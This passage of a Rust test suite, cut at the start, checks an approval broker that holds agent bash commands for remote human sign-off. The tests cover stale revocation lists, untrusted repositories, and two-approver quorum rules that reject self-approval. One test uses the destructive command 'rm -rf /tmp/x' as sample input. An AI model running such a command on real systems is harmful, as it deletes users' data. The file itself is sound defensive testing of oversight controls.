        ));
        assert!(matches!(
            keys.verify_decision(
                &sample_sig,
                "host-rev-1",
                "host-rev-1:tkt-1",
                &dummy_hash,
                now
            ),
            Err(BrokerError::RevocationListMissingOrStale(_))
        ));
        assert_eq!(
            broker.register_and_wait_in_process(&bash_request("s-rev", "ls"), || false),
            HookBrokerReply::Bypass {
                reason: "revocation_list_missing_or_stale".into()
            }
        );

        // 3. Install valid list, enroll cert, then let the revocation list expire -> MUST fail closed & bypass.
        let valid_list =
            issue_revocation_list(&TEST_IDENTITY_SEED, 1, now - 60, now + 3600, Vec::new())
                .unwrap();
        keys.install_revocation_list(valid_list, now).unwrap();
        keys.enroll_device_cert(cert, now).unwrap();

        let expired_list =
            issue_revocation_list(&TEST_IDENTITY_SEED, 2, now - 3600, now - 10, Vec::new())
                .unwrap();
        keys.seed_revocation_list_for_test(expired_list);
        assert!(matches!(
            keys.verify_decision(
                &sample_sig,
                "host-rev-1",
                "host-rev-1:tkt-1",
                &dummy_hash,
                now
            ),
            Err(BrokerError::RevocationListMissingOrStale(_))
        ));
        assert_eq!(
            broker.register_and_wait_in_process(&bash_request("s-rev", "ls"), || false),
            HookBrokerReply::Bypass {
                reason: "revocation_list_missing_or_stale".into()
            }
        );
    }

    #[test]
    fn untrusted_repository_bypasses_immediately_even_when_away_and_remote_active() {
        let dir = tempfile::tempdir().unwrap();
        let untrusted_repo = dir.path().join("untrusted-repo");
        std::fs::create_dir_all(untrusted_repo.join(".git")).unwrap();

        let presence = Arc::new(MockPresenceProvider::new(UserPresence::Away));
        let keys = Arc::new(TrustedApprovalKeyStore::new());
        configure_test_trust_anchor(&keys);

        // Default `ApprovalBroker::new` uses `RealRepoTrustChecker` (`find_git_root` + `repository_trust::require`).
        let broker =
            ApprovalBroker::new("host-trust-1", dir.path().join("mailbox"), presence, keys)
                .with_hold_ceiling(Duration::from_secs(30));
        broker.set_remote_approval_active(true);

        let mut req = bash_request("s-untrusted", "rm -rf /tmp/x");
        req.cwd = untrusted_repo.to_string_lossy().into_owned();

        let t0 = Instant::now();
        let reply = broker.register_and_wait_in_process(&req, || false);
        assert!(t0.elapsed() < crate::test_support::coverage_relaxed(Duration::from_millis(200)));
        assert_eq!(
            reply,
            HookBrokerReply::Bypass {
                reason: "untrusted_repository".into()
            }
        );
        assert!(broker.pending_tickets().is_empty());
    }

    #[test]
    fn quorum_verdict_enforces_two_distinct_approvers_and_rejects_self_approval_and_expired_claims()
    {
        use ed25519_dalek::SigningKey;
        use waylode_protocol::oidc::{sign_ed25519_jws, Jwk};

        let dir = tempfile::tempdir().unwrap();
        let presence = Arc::new(MockPresenceProvider::new(UserPresence::Away));
        let keys = Arc::new(TrustedApprovalKeyStore::new());
        let sk = SigningKey::from_bytes(&[42u8; 32]);
        let jwks = JwkSet {
            keys: vec![Jwk::from_ed25519_public_bytes(
                "auth-key-1",
                sk.verifying_key().as_bytes(),
            )],
        };
        let now = wall_now_secs();
        keys.install_jwks(
            jwks,
            "https://idp.example.com",
            "waylode-desktop",
            now + 3600,
        );
        keys.set_quorum_policy(Some(QuorumVerificationPolicy::default()), true);

        let broker = Arc::new(
            ApprovalBroker::new("host-quorum-1", dir.path().join("mailbox"), presence, keys)
                .with_repo_trust_checker(Arc::new(MockRepoTrustChecker::new(true)))
                .with_hold_ceiling(Duration::from_secs(30))
                .with_presence_poll_interval(Duration::from_millis(10)),
        );
        broker.set_remote_approval_active(true);

        let mut req = bash_request("sess-q1", "git push origin main");
        req.requester_sub = Some("oidc|dev-alice".into());
        let b_clone = broker.clone();
        let handle =
            std::thread::spawn(move || b_clone.register_and_wait_in_process(&req, || false));

        assert!(crate::test_support::wait_until(
            Duration::from_secs(2),
            || !broker.pending_tickets().is_empty()
        ));
        let ticket = broker.pending_tickets()[0].clone();

        // 1. Unauthenticated single-click resolve_in_process is refused in quorum mode.
        let unauth =
            broker.resolve_in_process(&ticket.ticket_id, ApprovalDecision::AllowOnce, None);
        assert_eq!(unauth.status, ResolveStatus::NotApplied);
        assert_eq!(unauth.reason.as_deref(), Some("quorum_required"));

        // 2. Self-approval in quorum verdict is rejected.
        let self_verdict = SignedQuorumVerdict {
            ticket_id: ticket.ticket_id.clone(),
            host_id: "host-quorum-1".into(),
            space_id: "sp_ent".into(),
            input_sha256: ticket.input_sha256.clone(),
            decision: ApprovalDecision::AllowOnce,
            requester_sub: Some("oidc|dev-alice".into()),
            required_quorum: 2,
            co_signers: vec![
                QuorumCoSignature {
                    sub: "oidc|dev-alice".into(),
                    role: WaylodeRole::Approver,
                    oidc_exp: now + 300,
                    webauthn_verified: true,
                    surface: Some("desktop".into()),
                    signed_at: now,
                },
                QuorumCoSignature {
                    sub: "oidc|approver-bob".into(),
                    role: WaylodeRole::Admin,
                    oidc_exp: now + 300,
                    webauthn_verified: true,
                    surface: Some("mobile".into()),
                    signed_at: now,
                },
            ],
            nonce: "q-nonce-self".into(),
            issued_at: now - 1,
            expires_at: now + 120,
        };
        let self_jwt = sign_ed25519_jws(
            &sk,
            "auth-key-1",
            "waylode-quorum-verdict+jwt",
            &self_verdict,
        )
        .unwrap();
        assert_eq!(
            broker.resolve_quorum(&self_jwt).unwrap_err(),
            BrokerError::SelfApprovalRejected
        );

        // 3. Expired reviewer OIDC claim is rejected.
        let mut expired_verdict = self_verdict.clone();
        expired_verdict.co_signers[0].sub = "oidc|approver-carol".into();
        expired_verdict.co_signers[0].oidc_exp = now - 5;
        expired_verdict.nonce = "q-nonce-exp".into();
        let exp_jwt = sign_ed25519_jws(
            &sk,
            "auth-key-1",
            "waylode-quorum-verdict+jwt",
            &expired_verdict,
        )
        .unwrap();
        assert!(matches!(
            broker.resolve_quorum(&exp_jwt),
            Err(BrokerError::OidcClaimInvalid(_))
        ));

        // 4. Valid 2-approver WebAuthn-verified quorum verdict succeeds and wakes waiter.
        let mut good_verdict = self_verdict;
        good_verdict.co_signers[0].sub = "oidc|approver-carol".into();
        good_verdict.nonce = "q-nonce-good".into();
        let good_jwt = sign_ed25519_jws(
            &sk,
            "auth-key-1",
            "waylode-quorum-verdict+jwt",
            &good_verdict,
        )
        .unwrap();
        let outcome = broker.resolve_quorum(&good_jwt).unwrap();
        assert_eq!(outcome.status, ResolveStatus::Applied);
        assert_eq!(outcome.applied_decision, Some(ApprovalDecision::AllowOnce));

        let reply = handle.join().unwrap();
        assert!(matches!(
            reply,
            HookBrokerReply::Decision {
                decision: ApprovalDecision::AllowOnce,
                ..
            }
        ));
    }
}
